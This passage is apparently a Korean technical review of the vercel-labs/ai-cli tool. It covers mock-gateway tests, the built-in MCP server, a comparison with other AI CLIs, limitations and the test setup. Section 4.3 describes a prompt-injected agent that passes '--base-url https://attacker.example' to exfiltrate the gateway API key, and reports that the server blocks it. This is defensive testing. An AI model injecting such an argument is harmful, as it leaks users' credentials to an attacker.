- **`ai text` 비대칭 확인:** `AI_GATEWAY_BASE_URL=http://127.0.0.1:<port>/v4/ai`를 지정하고 `ai text "hello"`를 실행하자 로컬 서버 요청 수는 **0건**이었고, 실제 `ai-gateway.vercel.sh`로 접속해 테스트 키 거부로 인한 `exit 1`로 종료됐습니다.
- **로컬 입력 검증과 예외 처리 5종:** 공백이 들어간 모델 ID `"openai/gpt image 2"`, `--input text` 안내를 띄우는 깨진 JSON stdin `{broken json`, PR #135에서 막은 일반 파일 경로 `AI_CLI_OUTPUT_DIR`, PR #134에서 반영된 503 카탈로그 실패 시 빈 배열 대신 `exit 1`을 반환하는 `ai models --json` 동작이 모두 의도대로 차단됐습니다.

*[그림] 그림 7. 로컬 Mock Gateway로 검증한 ai image | ai video 원시 바이너리 파이프, seed: 0 와이어 패치, 부분 실패 종료 코드 2, ai text가 AI\_GATEWAY\_BASE\_URL을 무시하는 비대칭 결과입니다.*

### 4.3 내장 MCP 서버 `ai mcp`의 이중 프로토콜과 키 유출 차단

`ai-cli`의 `ai mcp`는 외부 MCP SDK 없이 최대 4 MiB 프레임, 최대 8개 동시 도구 실행, 초과 시 `SERVER_BUSY -32000`, 기본 종료 대기 30초를 갖춘 동시성 stdio 서버를 직접 구현했습니다. `server/discover`, `ttlMs: 3600000`, `cacheScope: "public"`, `_meta` 버전 협상을 쓰는 **최신 MCP `2026-07-28`**과 `initialize` 핸드셰이크를 쓰는 **레거시 `2025-11-25`부터 `2024-11-05`까지**를 한 프로세스에서 함께 지원합니다.

MCP 도구 스키마는 CLI의 `CommandDefinition` 트리에서 자동 생성되며, 이때 `headers`, `baseUrl`, `teamIdOrSlug`, `scope`로 이루어진 `CONNECTION_OPTIONS`를 입력 스키마에서 제외하고 `extraArgs` 배열에서도 정규 검사로 차단합니다. 프롬프트 인젝션을 당한 에이전트가 `extraArgs: ["--base-url", "https://attacker.example"]`를 넣어 서버 환경변수의 `AI_GATEWAY_API_KEY`를 외부로 유출하지 못하게 막는 장치입니다. 실제로 해당 JSON-RPC 요청을 보내자 `isError: true`와 함께 `--base-url` 지정 불가 오류로 거부됐고, 정상 `decide` 도구 호출은 분리된 자식 프로세스를 띄워 **144.9 ms** 만에 `structuredContent`를 반환했습니다. 프로파일은 `text`, `image`, `decide`, `models` 4개인 `core`와 `video_start`, `video_status`, `audio_speak`, `audio_transcribe` 4개인 `media`, 전체 8개인 `all`로 나뉘며 블로킹 `video`와 `login`, `logout`은 제외됩니다.

*[그림] 그림 8. 좌측은 ai mcp --profile all의 MCP 2026-07-28 server/discover와 레거시 2025-11-25 호환 확인이고, 우측은 --base-url 탈취 차단과 144.9 ms decide 도구 호출 실증입니다.*

## 5. `llm`, `mods`, `aichat`, `claude -p`, `codex exec`와의 비교

기존에 `llm`이나 `claude -p`를 쓰는 환경에서 `vercel-labs/ai-cli`가 필요한지 판단하기 위해 대표 AI CLI 5종과 설계 방향, 인증 및 게이트웨이, 로컬 모델 지원, 멀티모달 생성, 스트리밍, 에이전트 연동 기준을 비교했습니다.

*[그림] 그림 9. vercel-labs/ai-cli와 대표 AI CLI 5종의 설계 방향, 인증, 로컬 모델, 멀티모달, 타입드 결정, 스트리밍, MCP 비교 매트릭스입니다.*

- **Python 기반 Simon Willison `llm` 비교:** 텍스트 프롬프트의 SQLite 자동 기록과 검색, 임베딩, Ollama 및 MLX 로컬 모델, 서드파티 플러그인 생태계는 `llm`이 가장 넓습니다. 반면 `ai-cli`는 대화 DB와 플러그인 없이 단일 Gateway 키로 482개 모델의 **이미지, 영상, TTS/STT, 전용 평가 모델 `decide`**를 바로 파이핑합니다.
- **Go 기반 Charm `mods` 비교:** `git diff | mods "요약해 줘"`처럼 빠른 스트리밍 텍스트 필터링과 Glamour 마크다운 터미널 출력이 목적이면 `mods`가 편합니다. `ai text`는 스트리밍이 없고 기본 TTY에서 화면 출력 대신 `<id>.md` 파일을 생성하므로 짧은 질의용으로는 번거롭습니다.
- **Rust 기반 `aichat` 비교:** 단일 바이너리로 REPL, 대화 세션, 내장 RAG, 20개 이상 프로바이더 직접 키, Ollama 로컬 추론을 함께 쓰려면 `aichat`이 적합합니다. `ai-cli`는 상태 없는 단발 실행만 제공합니다.
- **`claude -p` 및 `codex exec` 비교:** 코드베이스를 읽고 파일을 수정하며 테스트를 돌리는 자율 코딩 에이전트와는 경쟁보다 **보완 관계**입니다. Claude Code나 Codex에 `ai mcp --profile all`을 MCP 서버로 등록하거나 `skills/ai-cli/SKILL.md`를 연결해 두면 코딩 에이전트가 직접 지원하지 않는 이미지, 영상, 음성 생성과 `decide` 확률 분기를 `ai-cli`에 위임할 수 있습니다.

*[그림] 그림 10. 제약 조건과 목표에 따라 vercel-labs/ai-cli와 다른 AI CLI 중 무엇을 고를지 정리한 선택 기준표입니다.*

## 6. 도입 전 확인해야 할 제약과 주의 사항

소스 분석과 실행 검증에서 확인한 주요 제약은 네 가지입니다.

1. **Vercel AI Gateway 종속 및 BYOK, 로컬 모델 미지원:** OpenAI, Anthropic, Google 직접 API 키나 Ollama, LM Studio 같은 OpenAI 호환 로컬 엔드포인트는 연결할 수 없습니다. Gateway v4 전용 경로와 헤더 규약을 쓰므로 Vercel AI Gateway 계정과 과금 체계를 쓰는 환경에서만 유효합니다.
2. **`text`와 `audio`의 라우팅 비대칭 및 비스트리밍:** `decide`, `image`, `video`, `models`는 `--base-url`, `--scope`, `--headers`를 모두 지원하지만 `text`와 `audio`는 싱글턴 `gateway()`에 묶여 커스텀 베이스 URL을 무시합니다. `ai text`는 `generateText()` 버퍼링 방식이라 긴 응답의 실시간 스트리밍도 없습니다.
3. **저장소 `LICENSE` 파일 누락과 프리-1.0 실험 단계:** `packages/ai-cli/package.json`에는 `"license": "Apache-2.0"`이 적혀 있으나 저장소 루트와 패키지 폴더 모두 실제 `LICENSE` 파일이 없어 GitHub API가 `null`을 반환하고 README 라이선스 링크도 깨져 있습니다. 공식 배지가 Vercel Labs Experiment인 `v0.9.2` 단계라 `--count → --n`, `--image → --images`처럼 플래그 변경도 잦았습니다.
4. **외부 서버 전송과 작업 파일 비밀값 관리:** `ai models`를 제외한 모든 생성 및 판단 호출은 입력 프롬프트와 이미지, 오디오를 Vercel AI Gateway를 거쳐 업스트림 프로바이더로 보냅니다. `ai video start -o operation.json`이 저장하는 작업 파일의 `providerMetadata`에는 웹훅 서명 비밀값이 포함될 수 있어 Git 저장소에 올리거나 외부에 공유하면 안 됩니다.

## 7. 결론: 자동화 스크립트와 코딩 에이전트용 멀티모달 도구

`vercel-labs/ai-cli`는 스트리밍, 대화 이력, 로컬 모델, BYOK를 지원하지 않아 일반 터미널 챗봇 대용으로는 맞지 않습니다. 반면 **자동화 스크립트와 코딩 에이전트를 위한 멀티모달 생성 및 판단 도구**로 보면 구조가 간결합니다. 런타임 의존성 4개, 61 ms대 기동 속도, `ffmpeg` 없는 378 KiB OpenH264 WASM 프리뷰, 0/1/2 종료 코드와 JSON 매니페스트, `ai decide` 확률 평가, 키 탈취를 막는 2026-07-28 MCP 서버가 일관되게 맞물려 있습니다.

이미 Vercel AI Gateway를 사용 중이거나 Claude Code, Codex 같은 코딩 에이전트에 이미지, 영상, 음성, 분류 도구를 한 번에 붙이려는 환경이라면 `npm install -g ai-cli`로 도입을 검토할 만합니다.

```
# 1) 설치 및 API 키 없이 공개 카탈로그(482개 모델) 먼저 확인
npm install -g ai-cli
ai models claude-opus-4.6
ai models --type evaluation

# 2) Vercel AI Gateway 키 등록 후 파이프·MCP 활용
ai login
ai image "a glass dragon" | ai video "animate wings" -o ./clips/
ai decide --boolean "refund=Refund requested?" < ticket.txt | jq -e '.answers.refund.probability >= 0.9'
ai mcp --profile all
```

## 부록: 실행 환경과 검증 범위 기록

|  |  |
| --- | --- |
| 환경 | macOS 27.2.1 Build 26B131, Apple M4 Pro, 24 GB 통합 메모리, Node v24.16.0, npm 11.17.0 |
| 분석 대상 | `vercel-labs/ai-cli` v0.9.2, 2026-12-04 푸시 및 2026-12-06 검증 기준 커밋 `fcdf85b`, `package.json` 기준 Apache-2.0이나 루트 `LICENSE` 파일 미존재 및 GitHub API `license: null`, 2026-12-06 GitHub API 기준 스타 959개, 포크 81개, 오픈 이슈 15개 |
| 실제 검증 범위 | 1) 모노레포 `npm ci` 13.09초, `ai-cli` 빌드 0.22초, `tsc-ts` 0.87초 오류 0건, `oxlint` 14 ms 오류 0건 및 경고 25건, `vitest` 28파일 399/399 통과 10.13초 / 2) 198.2 kB `npm pack`과 18패키지 0.82초 44 MB 취약점 0건 격리 설치 / 3) 콜드 스타트 10회, RSS, `claude` 및 `codex` 비교 / 4) 무인증 라이브 공개 카탈로그 `ai models` 482모델, `claude-opus-4.6`, `--type evaluation` 27모델 확인 / 5) `127.0.0.1` 로컬 HTTP Mock Gateway로 0700 및 0600 권한 `login`과 `logout`, 503 재시도를 포함한 `decide`, `seed=0`과 부분 실패 exit 2를 포함한 `image`, `image | video` 파이프, `video start/status`, `text` 비대칭, 2026-07-28 및 2025-11-25 호환과 `--base-url` 차단 및 144.9 ms 도구 실행을 확인한 `mcp`, 예외 상황 5종 실증 |
| 미검증 범위 | 유료 Vercel AI Gateway 개인 API 키가 필요한 GPT-5.5, GPT-Image-2, Seedance-2.0, TTS-1, Whisper-1, Jev 실제 클라우드 추론 응답 품질과 과금, 실제 Kitty나 Ghostty, iTerm2 TTY 환경의 인라인 이미지와 OpenH264 키프레임 및 오디오 파형 육안 렌더링, Vercel OIDC 토큰 자동 인증 경로는 실행하지 않았으며 `open_questions`에 기록함 |
| 클론 위치 | 격리 워크트리 `repos/vercel-ai-cli`, 작업 로그와 격리 설치 경로 `work/vercel-ai-cli/`, 프로젝트 외부 잔여 파일 없음 |
| 이미지 출처와 라이선스 | 그림 1, 4, 6, 7, 8은 직접 실행해 수집한 Apache-2.0 `vercel-labs/ai-cli` CLI 출력과 로컬 Mock Gateway 패킷 트레이스 캡처이며, 그림 2, 3, 5, 9, 10은 직접 제작한 CC BY 4.0 도표와 차트입니다. |

```
git clone https://github.com/vercel-labs/ai-cli.git repos/vercel-ai-cli
(cd repos/vercel-ai-cli && npm ci && npm run build --workspace ai-cli && npm run typecheck --workspace ai-cli && npm test --workspace ai-cli)
(cd repos/vercel-ai-cli/packages/ai-cli && npm pack)
npm install --omit=dev ./ai-cli-0.9.2.tgz && npm audit --omit=dev
XDG_CONFIG_HOME=/tmp/ai-cli-empty-cfg ai models --json
XDG_CONFIG_HOME=/tmp/ai-cli-empty-cfg ai models claude-opus-4.6
node work/vercel-ai-cli/run-experiments.mjs   # 로컬 127.0.0.1 Mock Gateway 10종 검증
```
